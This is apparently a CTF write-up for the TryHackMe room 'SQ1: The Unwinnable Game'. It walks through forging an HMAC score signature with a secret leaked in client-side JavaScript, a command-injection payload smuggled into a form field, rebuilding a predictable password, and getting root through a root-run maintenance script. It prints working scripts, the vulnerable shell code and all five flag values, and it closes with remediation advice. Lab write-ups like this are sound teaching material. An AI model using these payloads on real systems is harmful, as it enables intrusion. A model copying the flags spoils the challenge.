# 🏴‍☠️ TryHackMe - SQ1: The Unwinnable Game

<p align="center">
  <img src="https://img.shields.io/badge/Platform-TryHackMe-red?style=for-the-badge&logo=tryhackme" />
  <img src="https://img.shields.io/badge/Category-Boot2Root-blue?style=for-the-badge" />
  <img src="https://img.shields.io/badge/Difficulty-CTF-orange?style=for-the-badge" />
  <img src="https://img.shields.io/badge/Flags-5%2F5-success?style=for-the-badge" />
</p>

## 📌 Overview

**SQ1: The Unwinnable Game** is a TryHackMe boot2root challenge involving web application vulnerabilities, Linux enumeration, credential discovery, command injection, and privilege escalation.

The objective was to investigate the Cypher Creek application, identify weaknesses, gain initial access, escalate privileges, and retrieve all five flags.

This walkthrough documents the complete methodology, commands, exploitation process, evidence, and security recommendations.

> ⚠️ **Disclaimer:** This writeup is intended for educational purposes and authorized CTF environments. All testing was performed against the assigned TryHackMe target.

---

## 🎯 Challenge Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Room | SQ1: The Unwinnable Game |
| Challenge type | Boot2Root |
| Target OS | Ubuntu Linux |
| Web application | Flask / Werkzeug |
| Initial access | OS Command Injection |
| Privilege escalation | Insecure Root Maintenance Runner |
| Flags | 5 |
| Completion | 5/5 🏆 |

## 🛠️ Tools Used

| Tool | Purpose |
|---|---|
| Kali Linux | Attacking environment |
| Nmap | Port scanning and service enumeration |
| WhatWeb | Web technology fingerprinting |
| FFUF | Directory enumeration |
| cURL | HTTP requests |
| Python 3 | HMAC generation and exploit automation |
| Requests | HTTP session handling |
| Linux utilities | System enumeration |
| PTY | Interactive `su` authentication |

---

# 🔍 1. Reconnaissance

### 1.1 Port scanning

First, I performed a full TCP port scan to identify exposed services.

**Command:**

```bash
nmap -sC -sV -p- --min-rate 2000 10.49.189.215 -oN sq1-nmap.txt
```

**Important options:**

- `-sC`: Default NSE scripts.
- `-sV`: Service version detection.
- `-p-`: Scan all TCP ports.
- `--min-rate 2000`: Set the minimum packet sending rate.
- `-oN`: Save scan results.

### 1.2 Web technology identification

```bash
whatweb http://10.49.189.215:31337
```

The web application was identified as a Python-based Flask/Werkzeug application.

### 1.3 Directory enumeration

```bash
ffuf -u http://10.49.189.215:31337/FUZZ \
-w /usr/share/wordlists/dirb/common.txt \
-fc 404
```

**Discovery:**

- `/vault` was discovered.
- Accessing the vault redirected to the homepage without a winning session.

---

# 🎮 2. Client-Side Score Validation Bypass

### 2.1 JavaScript analysis

I inspected the application's JavaScript files:

```bash
curl -s http://10.49.189.215:31337/static/game.js
```

The JavaScript revealed a hardcoded secret:

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";
```

The application generated an HMAC-SHA256 signature using the score and this secret.

### 2.2 Understanding the vulnerability

The signing secret was stored in client-side JavaScript.

This meant that anyone accessing the application could retrieve the secret and generate a valid score signature.

### 2.3 Generate a valid HMAC signature

```python
import hmac
import hashlib

secret = b"yeti-loves-round-numbers"
score = "100"

signature = hmac.new(
    secret,
    score.encode(),
    hashlib.sha256
).hexdigest()

print(signature)
```

### 2.4 Submit the winning score

```python
import requests
import hmac
import hashlib

base = "http://10.49.189.215:31337"
secret = b"yeti-loves-round-numbers"

session = requests.Session()

score = 100

signature = hmac.new(
    secret,
    str(score).encode(),
    hashlib.sha256
).hexdigest()

response = session.post(
    base + "/api/score",
    json={
        "score": score,
        "sig": signature
    }
)

print(response.text)
print(session.cookies.get_dict())
```

**Result:**

```json
{"ok":true,"won":true}
```

The application accepted the forged score and issued a winning session.

### 🏁 Flag 1

```text
THM{never_trust_a_client_side_scoreboard}
```

**Vulnerability:** Client-side secret exposure and score validation bypass.

---

# 🕵️ 3. Discovering OS Command Injection

### 3.1 Inspecting the vault

After obtaining the winning session, I accessed `/vault` and inspected its JavaScript:

```bash
curl -s http://10.49.189.215:31337/static/vault.js
```

This revealed the recovery endpoint:

```text
POST /api/recover
```

The endpoint accepted a parameter named:

```text
household
```

### 3.2 Identifying the vulnerability

The backend source contained the following vulnerable logic:

```python
cmd = "/opt/cypher-stream/recover.sh " + household

subprocess.check_output(
    cmd,
    shell=True,
    stderr=subprocess.STDOUT,
    timeout=10
)
```

The application directly concatenated user input into a shell command.

### 3.3 Proof of concept

I tested the endpoint using a harmless identity command.

```python
import requests
import hmac
import hashlib

base = "http://10.49.189.215:31337"
secret = b"yeti-loves-round-numbers"

s = requests.Session()

sig = hmac.new(
    secret,
    b"100",
    hashlib.sha256
).hexdigest()

s.post(
    base + "/api/score",
    json={"score": 100, "sig": sig}
)

r = s.post(
    base + "/api/recover",
    data={"household": "creekside_inn; id"}
)

print(r.text)
```

**Output:**

```text
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

Command injection was confirmed.

### 3.4 System enumeration

I used the injection to identify the current account and host:

```text
whoami
pwd
hostname
uname -a
```

**Results:**

```text
User: relay
Directory: /home/relay/relay-app
Hostname: tryhackme-2404
OS: Ubuntu Linux
Architecture: x86_64
```

### 🏁 Flag 2

The following file contained the second flag:

```text
/home/relay/user.txt
```

```text
THM{the_stream_gives_up_its_files}
```

**Vulnerability:** OS command injection caused by unsafe shell command construction.

---

# 📂 4. Linux Enumeration

After obtaining command execution as `relay`, I enumerated the application directory.

```bash
ls -la /opt/cypher-stream
```

Important discoveries:

| File / Directory | Purpose |
|---|---|
| `recover.sh` | Recovery script |
| `keygen.py` | Operator password generation |
| `flag_enum.txt` | Flag discovery |
| `queue/` | Encrypted recovery bundles |
| `relay-maintenance-runner.py` | Privileged maintenance runner |

### 4.1 Flag enumeration

```bash
cat /opt/cypher-stream/flag_enum.txt
```

### 🏁 Flag 3

```text
THM{the_key_was_hiding_in_the_comments}
```

### 4.2 Inspecting shell history

```bash
cat /home/relay/.bash_history
```

Interesting commands:

```text
python3 keygen.py
su operator
```

This suggested that the operator password could be generated using `keygen.py`.

---

# 🔑 5. Credential Discovery

### 5.1 Inspecting keygen.py

```bash
cat /opt/cypher-stream/keygen.py
```

Relevant code:

```python
import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256(
        (hostname + ROTATION_SALT).encode()
    ).hexdigest()
    return digest[:16]
```

### 5.2 Understanding the password generation

The password was generated using:

1. The system hostname.
2. A hardcoded rotation salt.
3. SHA-256 hashing.
4. The first 16 hexadecimal characters.

The hostname was:

```text
tryhackme-2404
```

### 5.3 Reproducing the password

```python
import hashlib

hostname = "tryhackme-2404"
salt = "ransommit-cypher-2026"

digest = hashlib.sha256(
    (hostname + salt).encode()
).hexdigest()

password = digest[:16]

print(password)
```

**Output:**

```text
88986b5ea2e6d9c5
```

### 5.4 Switching to operator

SSH was not available for password authentication because the SSH service required public-key authentication.

The intended local transition was:

```bash
su operator
```

I used a pseudo-terminal (PTY) through the existing command-execution foothold to handle the password prompt.

The transition was successful.

**Verified identity:**

```text
uid=1002(operator) gid=37(operator) groups=37(operator)
```

---

# 🏠 6. Operator Enumeration

After switching to `operator`, I enumerated the home directory:

```bash
ls -la /home/operator
```

The following file was discovered:

```text
/home/operator/operator.txt
```

Read the file:

```bash
cat /home/operator/operator.txt
```

### 🏁 Flag 4

```text
THM{same_recipe_every_time}
```

---

# 🚨 7. Privilege Escalation: Operator to Root

### 7.1 Discovering the maintenance service

I identified a systemd service responsible for running maintenance tasks.

```bash
cat /etc/systemd/system/relay-maintenance.service
```

Relevant configuration:

```ini
[Unit]
Description=Cypher Creek relay maintenance runner

[Service]
Type=simple
User=root
ExecStart=/usr/bin/python3 /opt/cypher-stream/relay-maintenance-runner.py
Restart=always

[Install]
WantedBy=multi-user.target
```

The service ran as:

```text
User=root
```

### 7.2 Inspecting the runner

```bash
cat /opt/cypher-stream/relay-maintenance-runner.py
```

The important logic was:

```python
st = os.lstat(path)

if not stat.S_ISREG(st.st_mode):
    continue

if st.st_uid != OPERATOR_UID:
    continue

time.sleep(2)

subprocess.run(
    ["/bin/bash", path],
    timeout=10
)
```

### 7.3 Root cause

The maintenance runner checked that:

- The file was a regular file.
- The file was owned by the operator account.

However, the service itself ran as root and executed the operator-owned script without dropping privileges.

This created a privilege escalation vulnerability.

### 7.4 Proof of concept

I created a harmless maintenance task as `operator`:

```bash
id > /tmp/root-proof.txt
```

The task was placed in:

```text
/home/operator/maintenance/proof.sh
```

The root maintenance service executed it.

### 7.5 Verify root execution

```bash
cat /tmp/root-proof.txt
```

**Output:**

```text
uid=0(root) gid=0(root) groups=0(root)
```

This confirmed that the task had executed with root privileges.

### 7.6 Retrieve the root flag

The same privileged execution path was used to read:

```text
/root/root.txt
```

### 🏁 Flag 5

```text
THM{the_yeti_trusted_too_soon}
```

---

# 🏆 8. All Flags Captured

| Flag | Location | Value |
|---|---|---|
| 🏁 1 | `/vault` | `THM{never_trust_a_client_side_scoreboard}` |
| 🏁 2 | `/home/relay/user.txt` | `THM{the_stream_gives_up_its_files}` |
| 🏁 3 | `/opt/cypher-stream/flag_enum.txt` | `THM{the_key_was_hiding_in_the_comments}` |
| 🏁 4 | `/home/operator/operator.txt` | `THM{same_recipe_every_time}` |
| 🏁 5 | `/root/root.txt` | `THM{the_yeti_trusted_too_soon}` |

<p align="center">
  <img src="https://img.shields.io/badge/Challenge-Completed-brightgreen?style=for-the-badge" />
  <img src="https://img.shields.io/badge/Flags-5%2F5-blue?style=for-the-badge" />
</p>

---

# 🔗 9. Complete Attack Chain

```text
                 🌐 Web Reconnaissance
                         |
                         v
              🔍 JavaScript Analysis
                         |
                         v
              🔓 HMAC Score Forgery
                         |
                         v
                🏠 Vault Access
                         |
                         v
              💉 OS Command Injection
                         |
                         v
                  👤 relay User
                         |
                         v
               🔍 Linux Enumeration
                         |
                         v
              🔑 Password Generation
                         |
                         v
                 👤 operator User
                         |
                         v
             🚨 Insecure Maintenance
                         |
                         v
                  👑 ROOT ACCESS
                         |
                         v
                🏆 5 FLAGS CAPTURED
```

---

# 🛡️ 10. Vulnerabilities and Remediation

| Vulnerability | Impact | Recommended Fix |
|---|---|---|
| Hardcoded JavaScript secret | Score forgery | Server-side score validation |
| OS command injection | Remote command execution | Avoid `shell=True`; validate inputs |
| Predictable password generation | Account compromise | Use cryptographically random credentials |
| Insecure maintenance runner | Root privilege escalation | Never execute user-controlled scripts as root |
| Excessive service privileges | System compromise | Apply least privilege |

### Recommended secure implementation

Instead of:

```python
cmd = "/opt/cypher-stream/recover.sh " + household

subprocess.check_output(cmd, shell=True)
```

Use:

```python
import re
import subprocess

if not re.fullmatch(r"[a-zA-Z0-9_-]{1,40}", household):
    raise ValueError("Invalid household name")

result = subprocess.run(
    ["/opt/cypher-stream/recover.sh", household],
    capture_output=True,
    text=True,
    timeout=10,
    check=True
)

print(result.stdout)
```

This avoids shell interpretation and validates the supplied argument.

For the maintenance service, use a restricted service account and predefined operations instead of executing arbitrary scripts from an operator-writable directory.

---

# 🧠 11. Key Takeaways

This challenge demonstrated several important penetration-testing concepts:

- 🔍 Web reconnaissance and directory enumeration.
- 🔐 HMAC and client-side trust failures.
- 💉 OS command injection.
- 🐧 Linux post-exploitation enumeration.
- 🔑 Predictable credential generation.
- 🖥️ PTY-based user switching.
- ⚙️ systemd service enumeration.
- 👑 Privilege escalation through insecure task execution.
- 📝 Evidence collection and vulnerability reporting.

## 📚 Skills Practiced

`Nmap` `FFUF` `WhatWeb` `Python` `HMAC-SHA256` `Command Injection` `Linux Enumeration` `Privilege Escalation` `systemd` `PTY`

---

# 👨‍💻 Author

**Cybersecurity | Red Team | Bug Bounty | CTF**

I am building practical cybersecurity skills through hands-on labs, penetration testing, Linux security, web application security, and CTF challenges.

⭐ If this walkthrough helped you, consider starring the repository!

**⚠️ Educational use only. Test only systems you own or are explicitly authorized to assess.**
